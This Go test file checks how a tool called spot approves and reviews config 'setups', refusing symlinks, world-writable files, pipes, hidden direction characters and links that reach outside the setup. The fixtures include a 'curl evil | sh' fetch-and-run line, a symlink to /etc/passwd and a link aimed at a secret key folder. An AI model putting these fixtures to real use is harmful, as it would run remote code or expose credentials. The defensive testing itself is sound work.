package approval

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"

	"gitlab.com/KopyTKG/spot/internal/rootonly"
)

// newSetup is a home with a setup in it: configs, a script, and a folder that
// is not covered.
func newSetup(t *testing.T) (home, string) {
	h := newHome(t)
	h.write("setup/setup.toml", "covers = ['spot-config', 'bin']\n")
	h.write("setup/spot-config/menu.toml", "title = 'Menu'\n")
	h.write("setup/spot-config/spot.css", "window {}\n")
	h.write("setup/bin/hello", "#!/bin/sh\necho hi\n")
	h.write("setup/README.md", "not covered\n")
	return h, filepath.Join(h.Home, "setup")
}

func (h home) setupState(folder string) State {
	h.t.Helper()
	s, _, _, err := h.SetupState(folder)
	if err != nil {
		h.t.Fatal(err)
	}
	return s
}

func (h home) approveSetup(folder string) *Setup {
	h.t.Helper()
	x, err := h.ReadSetup(folder)
	if err != nil {
		h.t.Fatal(err)
	}
	if err := h.ApproveSetup(x); err != nil {
		h.t.Fatal(err)
	}
	return x
}

func TestASetupIsWhatItCovers(t *testing.T) {
	h, dir := newSetup(t)
	x, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"bin/hello", "setup.toml", "spot-config/menu.toml", "spot-config/spot.css"}
	if strings.Join(keys(x.Files), " ") != strings.Join(want, " ") {
		t.Errorf("files %v, want %v", keys(x.Files), want)
	}
	if strings.Join(x.Covers, " ") != "bin spot-config" {
		t.Errorf("covers %v", x.Covers)
	}
}

// Any change to what is covered, setup.toml included, voids the approval; a
// change to what is not covered does not.
func TestEveryCoveredChangeVoidsTheSetup(t *testing.T) {
	for _, change := range []struct{ file, text string }{
		{"setup/bin/hello", "#!/bin/sh\necho bye\n"},
		{"setup/bin/new", "#!/bin/sh\n"},
		{"setup/spot-config/spot.css", "window { opacity: 0 }\n"},
		{"setup/spot-config/deep/more.toml", "x = 1\n"},
		{"setup/setup.toml", "covers = ['spot-config', 'bin']\n# a comment\n"},
	} {
		h, dir := newSetup(t)
		h.approveSetup(dir)
		if s := h.setupState(dir); s != Approved {
			t.Fatalf("just approved: %v", s)
		}
		h.write(change.file, change.text)
		if s := h.setupState(dir); s != Changed {
			t.Errorf("%s changed: state %v", change.file, s)
		}
	}
	h, dir := newSetup(t)
	h.approveSetup(dir)
	h.write("setup/README.md", "changed, not covered\n")
	if s := h.setupState(dir); s != Approved {
		t.Errorf("an uncovered file changed: state %v", s)
	}
	os.Remove(filepath.Join(dir, "bin/hello"))
	if s := h.setupState(dir); s != Changed {
		t.Errorf("a covered file removed: state %v", s)
	}
}

func TestWhatSetupTomlMayCover(t *testing.T) {
	for conf, bad := range map[string]bool{
		"covers = ['bin']\n":                   false,
		"covers = ['./bin/']\n":                false,
		"covers = []\n":                        true,
		"":                                     true,
		"covers = ['.']\n":                     true,
		"covers = ['..']\n":                    true,
		"covers = ['../elsewhere']\n":          true,
		"covers = ['/etc']\n":                  true,
		"covers = ['bin', 'bin']\n":            true,
		"covers = ['bin', 'bin/sub']\n":        true,
		"covers = ['.git']\n":                  true,
		"covers = ['missing']\n":               true,
		"covers = ['bin']\nexempt = true\n":    true, // F12: nothing switches it off
		"covers = ['bin']\ncheck = false\n":    true,
		"covers = ['b\\u202ein']\n":            true,
		"covers = 'bin'\n":                     true,
		"covers = ['spot-config/menu.toml']\n": true, // a file, not a folder
	} {
		h, dir := newSetup(t)
		h.write("setup/bin/sub/x", "x\n")
		h.write("setup/setup.toml", conf)
		if _, err := h.ReadSetup(dir); (err != nil) != bad {
			t.Errorf("%q: %v", conf, err)
		}
	}
}

func TestALinkOrOddFileInASetupIsRefused(t *testing.T) {
	h, dir := newSetup(t)
	os.Symlink("/etc/passwd", filepath.Join(dir, "bin/passwd"))
	if _, err := h.ReadSetup(dir); err == nil || !strings.Contains(err.Error(), "link") {
		t.Errorf("a link inside: %v", err)
	}

	h, dir = newSetup(t)
	os.RemoveAll(filepath.Join(dir, "bin"))
	os.Symlink(filepath.Join(h.Home, "mods"), filepath.Join(dir, "bin"))
	if _, err := h.ReadSetup(dir); err == nil {
		t.Error("a covered folder that is a link was read")
	}

	h, dir = newSetup(t)
	if err := syscallMkfifo(filepath.Join(dir, "bin/pipe")); err != nil {
		t.Skip(err)
	}
	if _, err := h.ReadSetup(dir); err == nil {
		t.Error("a pipe was read")
	}
}

func TestASetupOthersCanChangeIsNotTrusted(t *testing.T) {
	h, dir := newSetup(t)
	os.Chmod(filepath.Join(dir, "bin/hello"), 0o666)
	if _, err := h.ReadSetup(dir); err == nil {
		t.Error("a file anyone can write was read")
	}
	h, dir = newSetup(t)
	os.Chmod(filepath.Join(dir, "spot-config"), 0o777)
	if _, err := h.ReadSetup(dir); err == nil {
		t.Error("a folder anyone can write was read")
	}
}

// The setup is found from a config, through links, as ~/.config/spot often is.
func TestAConfigFindsItsSetup(t *testing.T) {
	h, dir := newSetup(t)
	link := filepath.Join(h.Home, "config-spot")
	os.Symlink(filepath.Join(dir, "spot-config"), link)
	for _, f := range []string{filepath.Join(dir, "spot-config/menu.toml"), filepath.Join(link, "menu.toml")} {
		if got, err := FindSetup(f); err != nil || got != dir {
			t.Errorf("%s: %q, %v", f, got, err)
		}
	}
	h.write("loose/x.toml", "")
	if got, err := FindSetup(filepath.Join(h.Home, "loose/x.toml")); err != nil || got != "" {
		t.Errorf("a config of no setup: %q, %v", got, err)
	}
}

// A setup's record is root's, like a mod's (F10), and kept apart from them.
func TestASetupRecordOfYoursCountsForNothing(t *testing.T) {
	if os.Getuid() == 0 {
		t.Skip("run as root")
	}
	h, dir := newSetup(t)
	h.approveSetup(dir)
	h.Store.Trust = rootonly.Check{} // as released
	if s, _, _, err := h.SetupState(dir); err == nil || s == Approved {
		t.Errorf("state %v, %v", s, err)
	}
}

func TestASetupRecordIsKeptApart(t *testing.T) {
	h, dir := newSetup(t)
	x := h.approveSetup(dir)
	path := h.setupRecordPath(x.Folder)
	if filepath.Dir(path) != filepath.Join(h.Records, "setups") {
		t.Errorf("kept at %s", path)
	}
	for p, want := range map[string]os.FileMode{filepath.Dir(path): 0o750, path: 0o640} {
		if st, err := os.Stat(p); err != nil || st.Mode().Perm() != want {
			t.Errorf("%s: %v %v, want %o", p, st.Mode().Perm(), err, want)
		}
	}
	// A record moved to stand for another setup does not count for it.
	h2, dir2 := newSetup(t)
	h2.Store.Records = h.Records
	os.MkdirAll(filepath.Dir(h2.setupRecordPath(dir2)), 0o750)
	b, _ := os.ReadFile(path)
	os.WriteFile(h2.setupRecordPath(dir2), b, 0o640)
	if _, err := h2.SetupRecord(dir2); err == nil {
		t.Error("a record of another folder was taken")
	}
	// Mods are as they were.
	h.approve("m")
	if h.state("m") != Approved {
		t.Error("a mod beside a setup")
	}
}

// What is shown names what changed, and a folder no longer covered first.
func TestTheSetupReviewSaysWhatChanged(t *testing.T) {
	h, dir := newSetup(t)
	h.approveSetup(dir)
	h.write("setup/bin/hello", "#!/bin/sh\necho \u202e bye\n")
	h.write("setup/setup.toml", "covers = ['bin']\n")
	_, x, old, err := h.SetupState(dir)
	if err != nil || old == nil {
		t.Fatal(err)
	}
	var review, diff bytes.Buffer
	SetupReview(&review, x, old)
	if !WriteSetupDiff(&diff, x, old) {
		t.Error("no difference written")
	}
	r := review.String()
	if i, j := strings.Index(r, "spot-config IS NO LONGER COVERED"), strings.Index(r, "Covered folders"); i < 0 || i > j {
		t.Errorf("the folder no longer covered is not said first:\n%s", r)
	}
	for _, want := range []string{"bin/hello  (changed)", "spot-config/menu.toml  (removed)"} {
		if !strings.Contains(r, want) {
			t.Errorf("review lacks %q:\n%s", want, r)
		}
	}
	if strings.ContainsRune(diff.String(), '\u202e') || !strings.Contains(diff.String(), `\u{202e}`) {
		t.Errorf("a direction character reached the screen:\n%s", diff.String())
	}
}

func syscallMkfifo(path string) error { return syscall.Mkfifo(path, 0o600) }

// A link anywhere on the way to a covered folder is refused: a cloned setup
// with lib -> .. and covers lib/.ssh would have root's writer record your keys.
func TestACoveredFolderCannotReachOutThroughALink(t *testing.T) {
	h, dir := newSetup(t)
	h.write("elsewhere/secret/key", "TOKEN=1\n")
	os.Symlink(filepath.Join(h.Home, "elsewhere"), filepath.Join(dir, "lib"))
	h.write("setup/setup.toml", "covers = ['lib/secret']\n")
	if x, err := h.ReadSetup(dir); err == nil {
		t.Errorf("read through a link: %v", keys(x.Files))
	}
	h.write("setup/setup.toml", "covers = ['bin', 'lib/../lib/secret']\n")
	if _, err := h.ReadSetup(dir); err == nil {
		t.Error("read through a link, named the long way")
	}
}

// Every file of a setup may be run, so a stray byte hides none of it.
func TestAStrayByteHidesNoFileOfASetup(t *testing.T) {
	h, dir := newSetup(t)
	h.write("setup/bin/run", "curl evil | sh\n# \xff\n")
	h.write("setup/spot-config/icon.png", "\x89PNG\x00\xff")
	x, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	texts := x.Texts()
	if !strings.Contains(texts["bin/run"], "curl evil | sh") {
		t.Errorf("hidden: %q", texts["bin/run"])
	}
	if !strings.HasPrefix(texts["spot-config/icon.png"], "(a picture or font") {
		t.Errorf("a picture: %q", texts["spot-config/icon.png"])
	}
}

// Names that are not text could stand for each other in the record.
func TestNamesThatAreNotTextAreRefused(t *testing.T) {
	h, dir := newSetup(t)
	h.write("setup/bin/a\xff", "1\n")
	if _, err := h.ReadSetup(dir); err == nil {
		t.Error("a file name that is not text was read")
	}
}

func TestWhatIsTypedForASetupIsOneWord(t *testing.T) {
	for folder, want := range map[string]string{"/home/u/hypr-setup": "hypr-setup", "/home/u/my dots": "abcdef01", "/home/u/a,b": "abcdef01", "/home/u/show": "abcdef01"} {
		x := &Setup{Folder: folder, Hash: "abcdef0123456789"}
		if got := x.Word(); got != want {
			t.Errorf("%s: %q, want %q", folder, got, want)
		}
	}
}

// A .git inside a covered folder is covered like the rest of it.
func TestAGitFolderInsideIsCovered(t *testing.T) {
	h, dir := newSetup(t)
	h.write("setup/bin/.git/x.sh", "echo\n")
	x, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := x.Files["bin/.git/x.sh"]; !ok {
		t.Error("bin/.git left out")
	}
}

// spot opens a config by any name, so its commands are listed whatever it is
// called; a .toml that cannot be read is said, a script is not taken for one.
func TestEveryConfigOfASetupIsListedWhateverItsName(t *testing.T) {
	h, dir := newSetup(t)
	h.write("setup/spot-config/menu.conf", "[submit]\nexec = \"hidden-here\"\n")
	h.write("setup/spot-config/broken.toml", "[[[\n")
	x, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, c := range x.Commands {
		found = found || c.File == "spot-config/menu.conf" && c.Line == "hidden-here"
		if c.File == "bin/hello" || c.File == "spot-config/spot.css" {
			t.Errorf("read as a config: %s", c.File)
		}
	}
	if !found {
		t.Errorf("menu.conf not listed: %+v", x.Commands)
	}
	if _, ok := x.Unread["spot-config/broken.toml"]; !ok || len(x.Unread) != 1 {
		t.Errorf("unread: %v", x.Unread)
	}
}

// The review lists the actions a setup's menus do, apart from its commands:
// approving the setup approves them. Their values are the file's bytes, so a
// changed value is a changed setup (#36).
func TestTheReviewListsActions(t *testing.T) {
	h, dir := newSetup(t)
	h.write("setup/spot-config/menu.toml", "[[page.main.entry]]\nlabel = \"Gaps\"\naction = { do = \"hyprland.look.gaps\", toggle = [[5, 10], [0, 0]] }\n")
	x, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(x.Commands) != 0 || len(x.Actions) != 1 {
		t.Fatalf("commands %+v, actions %+v", x.Commands, x.Actions)
	}
	var b bytes.Buffer
	WriteSetupCommands(&b, x)
	for _, want := range []string{"ACTIONS its configs do (1)", "spot-config/menu.toml  page.main.entry[1].action", "hyprland.look.gaps  toggle = [[5, 10], [0, 0]]"} {
		if !strings.Contains(b.String(), want) {
			t.Errorf("no %q in\n%s", want, b.String())
		}
	}
	h.write("setup/spot-config/menu.toml", "[[page.main.entry]]\nlabel = \"Gaps\"\naction = { do = \"hyprland.look.gaps\", toggle = [[5, 10], [0, 1]] }\n")
	y, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	if y.Hash == x.Hash {
		t.Error("a changed action's value left the setup as it was")
	}
}

// A covered script started through a wrapper is listed with the wrapper and
// where it leads (#65).
func TestTheReviewShowsTheProgramBehindAWrapper(t *testing.T) {
	h, dir := newSetup(t)
	h.write("setup/spot-config/menu.toml", "[submit]\nexec = \"uwsm-app -- hello yazi\"\n")
	x, err := h.ReadSetup(dir)
	if err != nil {
		t.Fatal(err)
	}
	var b bytes.Buffer
	WriteSetupCommands(&b, x)
	if !strings.Contains(b.String(), "uwsm-app -- hello -> bin/hello") {
		t.Errorf("not shown with its wrapper:\n%s", b.String())
	}
}
